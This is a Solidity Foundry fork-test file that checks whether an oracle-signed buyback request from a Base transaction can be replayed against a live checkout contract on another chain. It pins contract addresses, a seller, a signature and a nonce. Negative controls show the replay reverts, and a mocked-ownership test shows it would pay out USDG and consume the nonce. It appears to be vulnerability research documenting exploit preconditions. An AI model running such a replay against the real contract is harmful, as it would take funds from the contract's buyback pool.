// SPDX-License-Identifier: MIT
pragma solidity ^0.8.28;

import {Test} from "forge-std/Test.sol";

interface IERC20Like {
    function balanceOf(address) external view returns (uint256);
}

interface INftLike {
    function ownerOf(uint256) external view returns (address);
    function burnToken(uint256) external;
}

interface IPumpBoxCheckout {
    struct BuybackRequest {
        address authorizedSeller;
        uint256 tokenId;
        uint256 buybackPrice;
        uint256 expirationTimestamp;
        uint256 nonce;
    }

    function oracleSigner() external view returns (address);
    function buybackFundBalance() external view returns (uint256);
    function buybackUsedNonces(uint256) external view returns (bool);
    function buyback(BuybackRequest calldata req, bytes calldata signature) external;
}

/// @notice Fresh-pin verification for EX-324 (Robinhood Chain, chainId 4663).
///         Historical Base tx 0x80f7e18b... signature is still cryptographically valid
///         for oracleSigner 0xEa81317c..., but the signed tokenId 36286 has never been
///         minted on Robinhood Chain (max tokenId 11316, totalSupply 11204 at pin).
contract ReplayFreshForkTest is Test {
    address constant RH_CHECKOUT = 0x641c14BB5DeBE0a5e22546f48292c388e42459db;
    address constant RH_NFT = 0x43fC8ac2D05a116dcAD5D57Be98F8E06b3d7f882;
    address constant RH_USDG = 0x5fc5360D0400a0Fd4f2af552ADD042D716F1d168; // symbol USDG (NOT USDC)
    address constant SELLER = 0x3dAFc6c6214B6eC116842a9146C334D85464cD9E;
    uint256 constant TOKEN_ID = 36286;
    uint256 constant BUYBACK_PRICE = 1580000; // 1.58 units, 6 decimals
    uint256 constant EXPIRATION = 1798913683; // 2027-01-02T18:14:43Z
    uint256 constant NONCE = 1798308883891184838;
    bytes constant SIG =
        hex"47ff4bb13cd0abc555a4d0b322f186463c41bacce23e58edc3d36e88948941ca5b50f64f4397c9ba0662b96827f61693c5413ca294c0e63db818108a221b921e1b";

    function _req() internal pure returns (IPumpBoxCheckout.BuybackRequest memory) {
        return IPumpBoxCheckout.BuybackRequest({
            authorizedSeller: SELLER,
            tokenId: TOKEN_ID,
            buybackPrice: BUYBACK_PRICE,
            expirationTimestamp: EXPIRATION,
            nonce: NONCE
        });
    }

    function test_oracleSignatureIsValidAndSameSignerOnBothChains() public view {
        require(block.chainid == 4663, "must fork Robinhood Chain");
        IPumpBoxCheckout.BuybackRequest memory req = _req();
        bytes32 inner = keccak256(abi.encode(req));
        bytes32 digest = keccak256(abi.encodePacked("\x19Ethereum Signed Message:\n32", inner));
        bytes32 r;
        bytes32 s;
        uint8 v;
        bytes memory sig = SIG;
        assembly {
            r := mload(add(sig, 32))
            s := mload(add(sig, 64))
            v := byte(0, mload(add(sig, 96)))
        }
        address recovered = ecrecover(digest, v, r, s);
        require(recovered != address(0), "bad sig");
        require(recovered == IPumpBoxCheckout(RH_CHECKOUT).oracleSigner(), "signer mismatch on RH");
        require(recovered == 0xEa81317c5138E21771e40d7E9fdC3dAe1eAcca55, "not base oracle signer");
        require(block.timestamp <= EXPIRATION, "signature expired");
        require(!IPumpBoxCheckout(RH_CHECKOUT).buybackUsedNonces(NONCE), "nonce used");
        require(IPumpBoxCheckout(RH_CHECKOUT).buybackFundBalance() >= BUYBACK_PRICE, "fund low");
    }

    function test_historicalReplayRevertsBecauseTokenNotMintedOnRH() public {
        require(block.chainid == 4663, "must fork Robinhood Chain");
        // Negative control: signed tokenId 36286 does not exist on Robinhood Chain.
        vm.expectRevert();
        IPumpBoxCheckout(RH_CHECKOUT).buyback(_req(), SIG);
    }

    function test_historicalReplayRevertsWhenSellerDoesNotOwnToken() public {
        require(block.chainid == 4663, "must fork Robinhood Chain");
        // Model owning the token with a different owner to prove the ownerOf gate.
        vm.mockCall(RH_NFT, abi.encodeWithSignature("ownerOf(uint256)", TOKEN_ID), abi.encode(address(0xBEEF)));
        vm.prank(SELLER);
        vm.expectRevert();
        IPumpBoxCheckout(RH_CHECKOUT).buyback(_req(), SIG);
    }

    function test_historicalReplayWithModeledOwnershipPaysAndConsumesNonce() public {
        require(block.chainid == 4663, "must fork Robinhood Chain");
        require(block.timestamp <= EXPIRATION, "signature expired");
        // Model precondition only: attacker holds the non-existent RH tokenId 36286.
        // Real Checkout bytecode, oracle signer, USDG balance and fund are live fork state.
        vm.mockCall(RH_NFT, abi.encodeWithSignature("ownerOf(uint256)", TOKEN_ID), abi.encode(SELLER));
        vm.mockCall(RH_NFT, abi.encodeWithSignature("burnToken(uint256)", TOKEN_ID), "");

        uint256 sellerBefore = IERC20Like(RH_USDG).balanceOf(SELLER);
        uint256 checkoutBefore = IERC20Like(RH_USDG).balanceOf(RH_CHECKOUT);
        uint256 fundBefore = IPumpBoxCheckout(RH_CHECKOUT).buybackFundBalance();

        vm.prank(SELLER);
        IPumpBoxCheckout(RH_CHECKOUT).buyback(_req(), SIG);

        require(IERC20Like(RH_USDG).balanceOf(SELLER) == sellerBefore + BUYBACK_PRICE, "seller not paid");
        require(IERC20Like(RH_USDG).balanceOf(RH_CHECKOUT) == checkoutBefore - BUYBACK_PRICE, "checkout not debited");
        require(IPumpBoxCheckout(RH_CHECKOUT).buybackFundBalance() == fundBefore - BUYBACK_PRICE, "fund not reduced");
        require(IPumpBoxCheckout(RH_CHECKOUT).buybackUsedNonces(NONCE), "nonce not consumed");
    }
}
